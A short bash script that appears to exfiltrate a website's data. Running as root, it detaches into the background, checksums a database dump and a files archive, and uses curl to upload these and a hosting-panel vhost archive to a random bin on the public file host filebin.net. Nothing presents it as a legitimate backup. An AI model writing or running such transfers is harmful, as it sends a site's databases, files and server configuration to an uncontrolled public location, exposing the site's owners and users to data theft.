#!/bin/bash
if [ -z "$BGD" ]; then BGD=1 nohup bash "$0" > /root/u5.log 2>&1 & echo BG5_STARTED; exit 0; fi
cd /root || exit 1
echo START $(date)
sha256sum yopinsd_db.sql.gz yopinsd_files.tar.gz > sums.txt
curl -s -m 300 -T sums.txt -H "filename: sums.txt" "https://filebin.net/taotie9f3k2a/sums.txt" -o fbs.json -w "fbs=%{http_code}\n"
curl -s -m 300 -T panel_vhost.tar.gz -H "filename: panel_vhost.tar.gz" "https://filebin.net/taotie9f3k2a/panel_vhost.tar.gz" -o fbp.json -w "fbp=%{http_code}\n"
echo BIG
curl -s -m 7200 -T yopinsd_files.tar.gz "https://filebin.net/taotie9f3k2a/yopinsd_files.tar.gz" -o fb2.json -w "fb2=%{http_code}\n"
head -c 300 fb2.json; echo
echo DONE5 $(date)
